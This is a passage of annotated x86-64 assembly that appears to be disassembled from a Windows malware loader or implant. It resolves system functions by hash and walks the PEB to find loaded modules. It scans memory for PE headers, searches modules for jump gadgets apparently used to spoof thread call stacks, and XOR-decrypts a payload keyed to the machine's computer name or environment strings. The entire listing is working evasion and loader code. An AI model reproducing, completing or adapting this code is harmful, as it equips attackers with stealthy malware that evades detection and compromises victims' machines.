.L1f21:
    mov rax, qword ptr [rbp + 0x20]
.L1f25:
    cmp qword ptr [r15 + 0xf0], 0
.L1f2d:
    mov dword ptr [rax], 0
.L1f33:
    je .L23f0
.L1f39:
    cmp qword ptr [r15 + 0xf8], 0
.L1f41:
    je .L2310
.L1f47:
    lea rax, [r15 + 0x208]
.L1f4e:
    cmp qword ptr [r15 + 0x1f0], 0
.L1f56:
    mov qword ptr [rsp + 0x38], rax
.L1f5b:
    je .L2340
.L1f61:
    mov rdx, qword ptr [r15 + 0xf0]
.L1f68:
    mov esi, 8
.L1f6d:
    test rdx, rdx
.L1f70:
    je short .L1f80
.L1f72:
    mov rcx, r15
.L1f75:
    call .L1520
.L1f7a:
    mov esi, eax
.L1f7c:
    add rsi, 8
.L1f80:
    mov qword ptr [rsp + 0x48], 8
.L1f89:
    mov rdx, qword ptr [r15 + 0xf8]
.L1f90:
    test rdx, rdx
.L1f93:
    je short .L1fa9
.L1f95:
    mov rcx, r15
.L1f98:
    call .L1520
.L1f9d:
    mov r13d, eax
.L1fa0:
    lea rax, [r13 + 8]
.L1fa4:
    mov qword ptr [rsp + 0x48], rax
.L1fa9:
    mov qword ptr [rsp + 0x40], 8
.L1fb2:
    mov rdx, qword ptr [r15 + 0x208]
.L1fb9:
    test rdx, rdx
.L1fbc:
    je short .L1fd2
.L1fbe:
    mov rcx, r15
.L1fc1:
    call .L1520
.L1fc6:
    mov r14d, eax
.L1fc9:
    lea rax, [r14 + 8]
.L1fcd:
    mov qword ptr [rsp + 0x40], rax
.L1fd2:
    mov r10d, dword ptr [r15 + 0x218]
.L1fd9:
    add rsi, qword ptr [rsp + 0x48]
.L1fde:
    add rsi, qword ptr [rsp + 0x40]
.L1fe3:
    test r10d, r10d
.L1fe6:
    jle short .L2020
.L1fe8:
    xor ebx, ebx
.L1fea:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L1ff0:
    mov rdx, qword ptr [r15 + rbx*8 + 0x220]
.L1ff8:
    mov eax, 8
.L1ffd:
    test rdx, rdx
.L2000:
    je short .L2010
.L2002:
    mov rcx, r15
.L2005:
    call .L1520
.L200a:
    mov eax, eax
.L200c:
    add rax, 8
.L2010:
    add rsi, rax
.L2013:
    add rbx, 1
.L2017:
    cmp dword ptr [r15 + 0x218], ebx
.L201e:
    jg short .L1ff0
.L2020:
    mov edx, esi
.L2022:
    xor ecx, ecx
.L2024:
    call .L1d50
.L2029:
    mov r9d, dword ptr [r15 + 0x218]
.L2030:
    mov r12, rax
.L2033:
    mov rbx, rax
.L2036:
    test r9d, r9d
.L2039:
    je short .L2096
.L203b:
    jle short .L2096
.L203d:
    lea r13, [r15 + 0x220]
.L2044:
    xor edi, edi
.L2046:
    xor ebx, ebx
.L2048:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2050:
    mov rdx, qword ptr [r13]
.L2054:
    mov r14d, 8
.L205a:
    test rdx, rdx
.L205d:
    je short .L206e
.L205f:
    mov rcx, r15
.L2062:
    call .L1520
.L2067:
    mov r14d, eax
.L206a:
    add r14, 8
.L206e:
    lea rcx, [r12 + rbx]
.L2072:
    mov rdx, r13
.L2075:
    mov r8d, 8
.L207b:
    add rbx, r14
.L207e:
    call .L2f70
.L2083:
    add edi, 1
.L2086:
    add r13, 8
.L208a:
    cmp dword ptr [r15 + 0x218], edi
.L2091:
    jg short .L2050
.L2093:
    add rbx, r12
.L2096:
    mov rdx, qword ptr [rsp + 0x38]
.L209b:
    mov rcx, rbx
.L209e:
    mov r8d, 8
.L20a4:
    lea r14, [rsp + 0x70]
.L20a9:
    call .L2f70
.L20ae:
    mov rdi, qword ptr [rsp + 0x40]
.L20b3:
    lea rdx, [r15 + 0xf8]
.L20ba:
    mov r8d, 8
.L20c0:
    lea rcx, [rbx + rdi]
.L20c4:
    call .L2f70
.L20c9:
    mov r13, qword ptr [rsp + 0x48]
.L20ce:
    lea rdx, [r15 + 0xf0]
.L20d5:
    mov r8d, 8
.L20db:
    add r13, rdi
.L20de:
    lea rdi, [rsp + 0x58]
.L20e3:
    lea rcx, [rbx + r13]
.L20e7:
    call .L2f70
.L20ec:
    mov eax, 0xffffff02
.L20f1:
    mov qword ptr [rsp + 0x48], rdi
.L20f6:
    mov rbx, qword ptr [r15 + 0x210]
.L20fd:
    mov word ptr [rsp + 0x58], ax
.L2102:
    lea rax, [rsp + 0x5b]
.L2107:
    lea rdi, [rsp + 0x68]
.L210c:
    mov edx, 0xffffff02
.L2111:
    mov qword ptr [rsp + 0x98], rax
.L2119:
    lea rax, [rsp + 0x5e]
.L211e:
    mov ecx, 0xffffff02
.L2123:
    mov r9, rdi
.L2126:
    mov r8d, 0xffffff02
.L212c:
    mov qword ptr [rsp + 0xa0], rax
.L2134:
    lea rax, [rsp + 0x61]
.L2139:
    mov rdi, rbx
.L213c:
    mov qword ptr [rsp + 0xa8], rax
.L2144:
    lea rax, [rsp + 0x64]
.L2149:
    mov qword ptr [rsp + 0xb0], rax
.L2151:
    mov rax, qword ptr [r15 + 0x10]
.L2155:
    mov byte ptr [rsp + 0x5a], 0xe3
.L215a:
    mov qword ptr [rsp + 0x78], rax
.L215f:
    mov rax, qword ptr [r15 + 8]
.L2163:
    mov word ptr [rsp + 0x5b], dx
.L2168:
    mov qword ptr [rsp + 0x80], rax
.L2170:
    mov rax, qword ptr [r15]
.L2173:
    mov byte ptr [rsp + 0x5d], 0xe5
.L2178:
    mov qword ptr [rsp + 0x88], rax
.L2180:
    lea rax, [rsp + 0x90]
.L2188:
    mov word ptr [rsp + 0x5e], cx
.L218d:
    mov rbx, rax
.L2190:
    mov byte ptr [rsp + 0x60], 0xe7
.L2195:
    mov word ptr [rsp + 0x61], r8w
.L219b:
    mov byte ptr [rsp + 0x63], 0xe6
.L21a0:
    mov dword ptr [rsp + 0x64], 0xe4ff4103
.L21a8:
    mov qword ptr [rsp + 0x68], 0
.L21b1:
    mov qword ptr [rsp + 0x40], rsi
.L21b6:
    test rdi, rdi
.L21b9:
    jne short .L21cc
.L21bb:
    add r14, 8
.L21bf:
    cmp rbx, r14
.L21c2:
    je short .L2200
.L21c4:
    mov rdi, qword ptr [r14]
.L21c7:
    test rdi, rdi
.L21ca:
    je short .L21bb
.L21cc:
    mov rax, qword ptr [rsp + 0x48]
.L21d1:
    xor r13d, r13d
.L21d4:
    movzx r8d, byte ptr [rax]
.L21d8:
    lea rdx, [rax + 1]
.L21dc:
    mov rcx, rdi
.L21df:
    call .L10f0
.L21e4:
    mov rdx, qword ptr [rsp + 0x68]
.L21e9:
    test rdx, rdx
.L21ec:
    jne short .L2240
.L21ee:
    add r13, 1
.L21f2:
    cmp r13, 5
.L21f6:
    je short .L21bb
.L21f8:
    mov rax, qword ptr [rbx + r13*8]
.L21fc:
    jmp short .L21d4
.L21fe:
    .byte 0x66,0x90   /* nop */
.L2200:
    xor r13d, r13d
.L2203:
    test r12, r12
.L2206:
    je short .L2225
.L2208:
    mov rax, qword ptr gs:[0x30]
.L2211:
    mov rax, qword ptr [rax + 0x60]
.L2215:
    mov r8, r12
.L2218:
    xor edx, edx
.L221a:
    mov rcx, qword ptr [rax + 0x30]
.L221e:
    call qword ptr [r15 + 0xc8]
.L2225:
    lea rsp, [rbp - 0x38]
.L2229:
    mov rax, r13
.L222c:
    pop rbx
.L222d:
    pop rsi
.L222e:
    pop rdi
.L222f:
    pop r12
.L2231:
    pop r13
.L2233:
    pop r14
.L2235:
    pop r15
.L2237:
    pop rbp
.L2238:
    ret
.L2239:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2240:
    mov rax, qword ptr [rbp + 0x20]
.L2244:
    mov rcx, r15
.L2247:
    mov rdi, r9
.L224a:
    mov rsi, qword ptr [rsp + 0x40]
.L224f:
    mov dword ptr [rax], 1
.L2255:
    call .L1520
.L225a:
    xor ecx, ecx
.L225c:
    mov qword ptr [rsp + 0xc0], 0
.L2268:
    mov qword ptr [rsp + 0xd8], 0
.L2274:
    mov ebx, eax
.L2276:
    movsxd rax, r13d
.L2279:
    lea rdx, [rsi + rbx + 8]
.L227e:
    mov qword ptr [rsp + 0xd0], rax
.L2286:
    mov qword ptr [rsp + 0xe0], rdx
.L228e:
    mov qword ptr [rsp + 0xc8], rax
.L2296:
    call .L1d50
.L229b:
    mov rdx, rdi
.L229e:
    mov r8d, 8
.L22a4:
    mov rcx, rax
.L22a7:
    mov qword ptr [rsp + 0xd8], rax
.L22af:
    call .L2f70
.L22b4:
    mov rax, qword ptr [rsp + 0xd8]
.L22bc:
    mov r8, rsi
.L22bf:
    mov rdx, r12
.L22c2:
    lea rcx, [rbx + rax + 8]
.L22c7:
    call .L2f70
.L22cc:
    mov rcx, qword ptr [rbp + 0x18]
.L22d0:
    lea rdx, [rsp + 0xc0]
.L22d8:
    call .L188
.L22dd:
    mov r8, qword ptr [rsp + 0xd8]
.L22e5:
    xor edx, edx
.L22e7:
    mov r13, rax
.L22ea:
    mov rax, qword ptr gs:[0x30]
.L22f3:
    mov rax, qword ptr [rax + 0x60]
.L22f7:
    mov rcx, qword ptr [rax + 0x30]
.L22fb:
    call qword ptr [r15 + 0xc8]
.L2302:
    jmp .L2203
.L2307:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2310:
    mov r8, qword ptr [r15 + 8]
.L2314:
    mov edx, 0x97ad5c6a   /* API hash 0x97ad5c6a -> BaseThreadInitThunk */
.L2319:
    mov rcx, r15
.L231c:
    call .Lfc0
.L2321:
    mov qword ptr [r15 + 0xf8], rax
.L2328:
    mov rcx, rax
.L232b:
    call .L1420
.L2330:
    mov qword ptr [r15 + 0xf8], rax
.L2337:
    jmp .L1f47
.L233c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2340:
    mov r8, qword ptr [r15]
.L2343:
    mov edx, 0xbc61eedd   /* API hash 0xbc61eedd -> NtQueryInformationThread */
.L2348:
    mov rcx, r15
.L234b:
    call .Lfc0
.L2350:
    xor edx, edx
.L2352:
    mov r8d, 1
.L2358:
    mov qword ptr [r15 + 0x1f0], rax
.L235f:
    mov rcx, rax
.L2362:
    call .L1870
.L2367:
    mov rcx, qword ptr [r15 + 0x1f0]
.L236e:
    mov word ptr [r15 + 0x1f8], ax
.L2376:
    call .L14a0
.L237b:
    mov dword ptr [rsp + 0x20], 8
.L2383:
    mov rcx, r15
.L2386:
    lea r9, [r15 + 0x208]
.L238d:
    mov qword ptr [r15 + 0x200], rax
.L2394:
    mov r8d, 9
.L239a:
    mov rdx, 0xfffffffffffffffe
.L23a1:
    mov qword ptr [rsp + 0x28], 0
.L23aa:
    call .L3ad0
.L23af:
    test eax, eax
.L23b1:
    jne .L1f61
.L23b7:
    mov rcx, qword ptr [r15 + 0x208]
.L23be:
    test rcx, rcx
.L23c1:
    je .L1f61
.L23c7:
    movabs rax, 0x7fefffffffff
.L23d1:
    cmp rcx, rax
.L23d4:
    jle short .L241b
.L23d6:
    call .L1420
.L23db:
    mov qword ptr [r15 + 0x208], rax
.L23e2:
    jmp .L1f61
.L23e7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L23f0:
    mov r8, qword ptr [r15]
.L23f3:
    mov edx, 0x4403dbad   /* API hash 0x4403dbad -> RtlUserThreadStart */
.L23f8:
    mov rcx, r15
.L23fb:
    call .Lfc0
.L2400:
    mov qword ptr [r15 + 0xf0], rax
.L2407:
    mov rcx, rax
.L240a:
    call .L1420
.L240f:
    mov qword ptr [r15 + 0xf0], rax
.L2416:
    jmp .L1f39
.L241b:
    mov r8, qword ptr [r15]
.L241e:
    mov rcx, r15
.L2421:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L2426:
    call .Lfc0
.L242b:
    mov qword ptr [r15 + 0x208], rax
.L2432:
    mov rcx, rax
.L2435:
    jmp short .L23d6
.L2437:
    nop
.L2438:
    nop
.L2439:
    nop
.L243a:
    nop
.L243b:
    nop
.L243c:
    nop
.L243d:
    nop
.L243e:
    nop
.L243f:
    nop
.L2440:
    push rbp
.L2441:
    mov r10, rcx
.L2444:
    xor eax, eax
.L2446:
    mov ecx, 0x63
.L244b:
    mov rbp, rsp
.L244e:
    push r14
.L2450:
    push r13
.L2452:
    push r12
.L2454:
    push rdi
.L2455:
    push rsi
.L2456:
    push rbx
.L2457:
    and rsp, 0xfffffffffffffff0
.L245b:
    sub rsp, 0x520
.L2462:
    lea r12, [rsp + 0x200]
.L246a:
    mov rdi, r12
.L246d:
    rep stosq
.L2470:
    mov eax, edx
.L2472:
    mov qword ptr [rsp + 0x4e0], r10
.L247a:
    mov qword ptr [rsp + 0x4e8], rax
.L2482:
    mov qword ptr [rsp + 0x4f0], r8
.L248a:
    mov qword ptr [rsp + 0x4f8], r9
.L2492:
    call .L98
.L2497:
    mov qword ptr [rsp + 0x4d8], rax
.L249f:
    mov rdx, qword ptr gs:[0x60]
.L24a8:
    movzx eax, byte ptr [rdx + 0xbc]
.L24af:
    and eax, 0x70
.L24b2:
    cmp al, 0x70
.L24b4:
    je .L2910
.L24ba:
    mov r8, qword ptr [rdx + 0x18]
.L24be:
    jmp short .L24c4
.L24c0:
    sub r8, 1
.L24c4:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L24ca:
    jne short .L24c0
.L24cc:
    movsxd rax, dword ptr [r8 + 0x3c]
.L24d0:
    lea rdx, [rax - 0x40]
.L24d4:
    cmp rdx, 0x3bf
.L24db:
    ja short .L24c0
.L24dd:
    cmp dword ptr [r8 + rax], 0x4550
.L24e5:
    jne short .L24c0
.L24e7:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L24ec:
    mov rcx, r12
.L24ef:
    mov qword ptr [rsp + 0x200], r8
.L24f7:
    call .Lfc0
.L24fc:
    mov r8d, 1
.L2502:
    xor edx, edx
.L2504:
    mov rcx, rax
.L2507:
    mov qword ptr [rsp + 0x348], rax
.L250f:
    call .L1870
.L2514:
    mov rcx, qword ptr [rsp + 0x348]
.L251c:
    mov word ptr [rsp + 0x350], ax
.L2524:
    call .L14a0
.L2529:
    mov r8, qword ptr [rsp + 0x200]
.L2531:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L2536:
    mov rcx, r12
.L2539:
    mov qword ptr [rsp + 0x358], rax
.L2541:
    call .Lfc0
.L2546:
    mov r8d, 1
.L254c:
    xor edx, edx
.L254e:
    mov rcx, rax
.L2551:
    mov qword ptr [rsp + 0x378], rax
.L2559:
    call .L1870
.L255e:
    mov rcx, qword ptr [rsp + 0x378]
.L2566:
    mov word ptr [rsp + 0x380], ax
.L256e:
    call .L14a0
.L2573:
    mov r8, qword ptr [rsp + 0x200]
.L257b:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L2580:
    mov rcx, r12
.L2583:
    mov qword ptr [rsp + 0x388], rax
.L258b:
    call .Lfc0
.L2590:
    mov r8, qword ptr [rsp + 0x200]
.L2598:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L259d:
    mov rcx, r12
.L25a0:
    mov qword ptr [rsp + 0x2c8], rax
.L25a8:
    call .Lfc0
.L25ad:
    mov r8, qword ptr [rsp + 0x200]
.L25b5:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L25ba:
    mov rcx, r12
.L25bd:
    mov qword ptr [rsp + 0x2e0], rax
.L25c5:
    call .Lfc0
.L25ca:
    mov r8, qword ptr [rsp + 0x200]
.L25d2:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L25d7:
    mov rcx, r12
.L25da:
    mov qword ptr [rsp + 0x2d8], rax
.L25e2:
    call .Lfc0
.L25e7:
    mov r8d, 1
.L25ed:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L25f2:
    xor ecx, ecx
.L25f4:
    mov qword ptr [rsp + 0x2c0], rax
.L25fc:
    mov qword ptr [rsp + 0x40], 0
.L2605:
    mov qword ptr [rsp + 0x48], 0
.L260e:
    call .L1180
.L2613:
    mov rcx, rax
.L2616:
    mov qword ptr [rsp + 0x48], rax
.L261b:
    call .L3080
.L2620:
    lea r9, [rsp + 0x40]
.L2625:
    xor r8d, r8d
.L2628:
    xor edx, edx
.L262a:
    add eax, eax
.L262c:
    mov ecx, 1
.L2631:
    mov word ptr [rsp + 0x40], ax
.L2636:
    add eax, 2
.L2639:
    mov word ptr [rsp + 0x42], ax
.L263e:
    lea rax, [rsp + 0x208]
.L2646:
    mov qword ptr [rsp + 0x20], rax
.L264b:
    call qword ptr [rsp + 0x2e0]
.L2652:
    mov r8d, 1
.L2658:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L265d:
    xor ecx, ecx
.L265f:
    mov qword ptr [rsp + 0x50], 0
.L2668:
    mov qword ptr [rsp + 0x58], 0
.L2671:
    call .L1180
.L2676:
    mov rcx, rax
.L2679:
    mov qword ptr [rsp + 0x58], rax
.L267e:
    call .L3080
.L2683:
    lea r9, [rsp + 0x50]
.L2688:
    xor r8d, r8d
.L268b:
    xor edx, edx
.L268d:
    add eax, eax
.L268f:
    mov ecx, 1
.L2694:
    mov word ptr [rsp + 0x50], ax
.L2699:
    add eax, 2
.L269c:
    mov word ptr [rsp + 0x52], ax
.L26a1:
    lea rax, [rsp + 0x210]
.L26a9:
    mov qword ptr [rsp + 0x20], rax
.L26ae:
    call qword ptr [rsp + 0x2e0]
.L26b5:
    mov edx, 0x7c671   /* API hash 0x0007c671 -> CreateThread */
.L26ba:
    mov rcx, r12
.L26bd:
    mov r8, qword ptr [rsp + 0x208]
.L26c5:
    call .Lfc0
.L26ca:
    mov rcx, r12
.L26cd:
    mov qword ptr [rsp + 0x278], rax
.L26d5:
    call .L3100
.L26da:
    mov rdx, qword ptr [rbp + 0x30]
.L26de:
    mov rcx, r12
.L26e1:
    call .L32e0
.L26e6:
    mov rdx, qword ptr [rax]
.L26e9:
    mov rbx, rax
.L26ec:
    test rdx, rdx
.L26ef:
    jne .L2a40
.L26f5:
    mov eax, dword ptr [rbx + 8]
.L26f8:
    test eax, eax
.L26fa:
    jne .L291f
.L2700:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2708:
    test rcx, rcx
.L270b:
    je .L2a4d
.L2711:
    call .L2ff0
.L2716:
    mov r13d, eax
.L2719:
    mov rax, qword ptr [rsp + 0x4c0]
.L2721:
    mov rdi, rax
.L2724:
    mov rcx, qword ptr [rsp + 0x4d0]
.L272c:
    mov edx, dword ptr [rsp + 0x4d0]
.L2733:
    mov r8d, dword ptr [rsp + 0x508]
.L273b:
    mov dword ptr [rsp + 0x60], edx
.L273f:
    mov esi, ecx
.L2741:
    test r8d, r8d
.L2744:
    je short .L278c
.L2746:
    test rax, rax
.L2749:
    je .L2ab6
.L274f:
    mov rcx, qword ptr [rsp + 0x510]
.L2757:
    mov dword ptr [rsp + 0x20], r13d
.L275c:
    mov r9, rdi
.L275f:
    mov rdx, rcx
.L2762:
    call .L200
.L2767:
    mov r8, qword ptr [rsp + 0x210]
.L276f:
    mov edx, 0xc5185ab8   /* 0xc5185ab8: unresolved API hash (used with export resolver) */
.L2774:
    mov rcx, r12
.L2777:
    call .Lfc0
.L277c:
    mov qword ptr [rsp + 0x2b8], rax
.L2784:
    mov rax, qword ptr [rsp + 0x4c0]
.L278c:
    test rax, rax
.L278f:
    je short .L27ce
.L2791:
    test r13d, r13d
.L2794:
    jle short .L27ce
.L2796:
    lea r8d, [r13 - 1]
.L279a:
    mov rdx, rdi
.L279d:
    xor eax, eax
.L279f:
    xor r9d, r9d
.L27a2:
    add r8, rdi
.L27a5:
    jmp short .L27bc
.L27a7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L27b0:
    movsxd rcx, eax
.L27b3:
    add rdx, 1
.L27b7:
    movzx esi, byte ptr [rsp + rcx + 0x60]
.L27bc:
    add eax, 1
.L27bf:
    xor byte ptr [rdx], sil
.L27c2:
    cmp eax, 4
.L27c5:
    cmove eax, r9d
.L27c9:
    cmp rdx, r8
.L27cc:
    jne short .L27b0
.L27ce:
    mov rcx, qword ptr [rsp + 0x4f0]
.L27d6:
    mov dword ptr [rsp + 0x20], r13d
.L27db:
    mov r9, rdi
.L27de:
    mov r8d, dword ptr [rsp + 0x4f8]
.L27e6:
    mov rdx, rcx
.L27e9:
    call .L200
.L27ee:
    mov rax, qword ptr [rsp + 0x4f8]
.L27f6:
    cmp qword ptr [rsp + 0x4c0], 0
.L27ff:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2807:
    je .L2aac
.L280d:
    lea rax, [rdx + rax - 8]
.L2812:
    mov rdx, rbx
.L2815:
    mov rcx, r12
.L2818:
    mov qword ptr [rsp + 0x500], rax
.L2820:
    call .L3f0
.L2825:
    mov r8, qword ptr [rbx + 0x24]
.L2829:
    xor edx, edx
.L282b:
    mov rax, qword ptr gs:[0x30]
.L2834:
    mov rax, qword ptr [rax + 0x60]
.L2838:
    mov rcx, qword ptr [rax + 0x30]
.L283c:
    call qword ptr [rsp + 0x2c8]
.L2843:
    mov r8, qword ptr [rbx + 0x10]
.L2847:
    xor edx, edx
.L2849:
    mov rax, qword ptr gs:[0x30]
.L2852:
    mov rax, qword ptr [rax + 0x60]
.L2856:
    mov rcx, qword ptr [rax + 0x30]
.L285a:
    call qword ptr [rsp + 0x2c8]
.L2861:
    mov r8, qword ptr [rbx + 0x3c]
.L2865:
    xor edx, edx
.L2867:
    mov rax, qword ptr gs:[0x30]
.L2870:
    mov rax, qword ptr [rax + 0x60]
.L2874:
    mov rcx, qword ptr [rax + 0x30]
.L2878:
    call qword ptr [rsp + 0x2c8]
.L287f:
    mov r8, qword ptr [rbx + 0x30]
.L2883:
    xor edx, edx
.L2885:
    mov rax, qword ptr gs:[0x30]
.L288e:
    mov rax, qword ptr [rax + 0x60]
.L2892:
    mov rcx, qword ptr [rax + 0x30]
.L2896:
    call qword ptr [rsp + 0x2c8]
.L289d:
    mov r8, rbx
.L28a0:
    xor edx, edx
.L28a2:
    mov rax, qword ptr gs:[0x30]
.L28ab:
    mov rax, qword ptr [rax + 0x60]
.L28af:
    mov rcx, qword ptr [rax + 0x30]
.L28b3:
    call qword ptr [rsp + 0x2c8]
.L28ba:
    mov r8, qword ptr [rsp + 0x510]
.L28c2:
    xor edx, edx
.L28c4:
    mov rax, qword ptr gs:[0x30]
.L28cd:
    mov rax, qword ptr [rax + 0x60]
.L28d1:
    mov rcx, qword ptr [rax + 0x30]
.L28d5:
    call qword ptr [rsp + 0x2c8]
.L28dc:
    mov r8, qword ptr [rsp + 0x4c0]
.L28e4:
    test r8, r8
.L28e7:
    je .L2a82
.L28ed:
    mov rax, qword ptr gs:[0x30]
.L28f6:
    mov rax, qword ptr [rax + 0x60]
.L28fa:
    xor edx, edx
.L28fc:
    mov rcx, qword ptr [rax + 0x30]
.L2900:
    call qword ptr [rsp + 0x2c8]
.L2907:
    xor ecx, ecx
.L2909:
    call qword ptr [rsp + 0x2c0]
.L2910:
    lea rsp, [rbp - 0x30]
.L2914:
    pop rbx
.L2915:
    pop rsi
.L2916:
    pop rdi
.L2917:
    pop r12
.L2919:
    pop r13
.L291b:
    pop r14
.L291d:
    pop rbp
.L291e:
    ret
.L291f:
    lea edx, [rax - 1]
.L2922:
    cmp edx, 1
.L2925:
    jbe .L2b27
.L292b:
    cmp eax, 3
.L292e:
    je .L2b88
.L2934:
    mov rdx, qword ptr [rbx + 0x10]
.L2938:
    test rdx, rdx
.L293b:
    je .L2700
.L2941:
    mov ecx, dword ptr [rbx + 0xc]
.L2944:
    test ecx, ecx
.L2946:
    je short .L2965
.L2948:
    xor eax, eax
.L294a:
    jmp short .L2954
.L294c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2950:
    mov rdx, qword ptr [rbx + 0x10]
.L2954:
    xor byte ptr [rdx + rax], cl
.L2957:
    mov ecx, dword ptr [rbx + 0xc]
.L295a:
    add rax, 1
.L295e:
    cmp ecx, eax
.L2960:
    ja short .L2950
.L2962:
    mov eax, dword ptr [rbx + 8]
.L2965:
    cmp eax, 4
.L2968:
    je .L2c96
.L296e:
    lea edx, [rax - 5]
.L2971:
    cmp edx, 1
.L2974:
    jbe .L2c05
.L297a:
    cmp eax, 7
.L297d:
    jne .L2700
.L2983:
    mov r8, qword ptr [rsp + 0x208]
.L298b:
    mov edx, 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L2990:
    mov rcx, r12
.L2993:
    call .Lfc0
.L2998:
    mov r8, qword ptr [rsp + 0x208]
.L29a0:
    mov edx, 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L29a5:
    mov rcx, r12
.L29a8:
    mov qword ptr [rsp + 0x268], rax
.L29b0:
    call .Lfc0
.L29b5:
    mov qword ptr [rsp + 0x270], rax
.L29bd:
    call qword ptr [rsp + 0x268]
.L29c4:
    mov r13, rax
.L29c7:
    test rax, rax
.L29ca:
    je .L2700
.L29d0:
    cmp byte ptr [rax], 0
.L29d3:
    mov rsi, rax
.L29d6:
    jne short .L29f2
.L29d8:
    jmp short .L2a2f
.L29da:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L29e0:
    mov rcx, rsi
.L29e3:
    call .L2ff0
.L29e8:
    lea rsi, [rsi + rax + 1]
.L29ed:
    cmp byte ptr [rsi], 0
.L29f0:
    je short .L2a2f
.L29f2:
    mov rdx, qword ptr [rbx + 0x10]
.L29f6:
    mov rcx, rsi
.L29f9:
    call .L3020
.L29fe:
    mov rdi, rax
.L2a01:
    test rax, rax
.L2a04:
    je short .L29e0
.L2a06:
    mov rcx, qword ptr [rbx + 0x10]
.L2a0a:
    call .L2ff0
.L2a0f:
    lea r14, [rdi + rax + 1]
.L2a14:
    mov rcx, r14
.L2a17:
    call .L2ff0
.L2a1c:
    mov rcx, r14
.L2a1f:
    mov rdx, rax
.L2a22:
    call .L1d50
.L2a27:
    mov qword ptr [rsp + 0x4c0], rax
.L2a2f:
    mov rcx, r13
.L2a32:
    call qword ptr [rsp + 0x270]
.L2a39:
    jmp .L2700
.L2a3e:
    .byte 0x66,0x90   /* nop */
.L2a40:
    mov rcx, r12
.L2a43:
    call .Ldc0
.L2a48:
    jmp .L26f5
.L2a4d:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2a55:
    mov rax, qword ptr [rsp + 0x4f8]
.L2a5d:
    mov r13d, 8
.L2a63:
    lea rcx, [rdx + rax - 8]
.L2a68:
    mov edx, 8
.L2a6d:
    call .L1d50
.L2a72:
    mov rdi, rax
.L2a75:
    mov rax, qword ptr [rsp + 0x4c0]
.L2a7d:
    jmp .L2724
.L2a82:
    mov rax, qword ptr gs:[0x30]
.L2a8b:
    mov rax, qword ptr [rax + 0x60]
.L2a8f:
    mov r8, rdi
.L2a92:
    xor edx, edx
.L2a94:
    mov rcx, qword ptr [rax + 0x30]
.L2a98:
    call qword ptr [rsp + 0x2c8]
.L2a9f:
    mov r8, qword ptr [rsp + 0x4c0]
.L2aa7:
    jmp .L28ed
.L2aac:
    lea rax, [rdx + rax - 0x10]
.L2ab1:
    jmp .L2812
.L2ab6:
    mov rax, qword ptr [rsp + 0x4f8]
.L2abe:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2ac6:
    lea r9, [rdx + rax - 8]
.L2acb:
    test r13d, r13d
.L2ace:
    jle short .L2b0d
.L2ad0:
    lea r8d, [r13 - 1]
.L2ad4:
    mov rdx, r9
.L2ad7:
    xor eax, eax
.L2ad9:
    xor r10d, r10d
.L2adc:
    add r8, r9
.L2adf:
    jmp short .L2af4
.L2ae1:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2ae8:
    movsxd rcx, eax
.L2aeb:
    add rdx, 1
.L2aef:
    movzx ecx, byte ptr [rsp + rcx + 0x60]
.L2af4:
    add eax, 1
.L2af7:
    xor byte ptr [rdx], cl
.L2af9:
    cmp eax, 4
.L2afc:
    cmove eax, r10d
.L2b00:
    cmp r8, rdx
.L2b03:
    jne short .L2ae8
.L2b05:
    mov r8d, dword ptr [rsp + 0x508]
.L2b0d:
    mov rcx, qword ptr [rsp + 0x510]
.L2b15:
    mov dword ptr [rsp + 0x20], r13d
.L2b1a:
    mov rdx, rcx
.L2b1d:
    call .L200
.L2b22:
    jmp .L2767
.L2b27:
    mov r8, qword ptr [rsp + 0x208]
.L2b2f:
    mov edx, 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L2b34:
    mov rcx, r12
.L2b37:
    call .Lfc0
.L2b3c:
    xor ecx, ecx
.L2b3e:
    mov edx, 0x104
.L2b43:
    mov qword ptr [rsp + 0x2a0], rax
.L2b4b:
    call .L1d50
.L2b50:
    mov dword ptr [rsp + 0x60], 0x104
.L2b58:
    xor ecx, ecx
.L2b5a:
    cmp dword ptr [rbx + 8], 1
.L2b5e:
    sete cl
.L2b61:
    mov qword ptr [rsp + 0x4c0], rax
.L2b69:
    mov rdx, rax
.L2b6c:
    lea r8, [rsp + 0x60]
.L2b71:
    add ecx, 1
.L2b74:
    call qword ptr [rsp + 0x2a0]
.L2b7b:
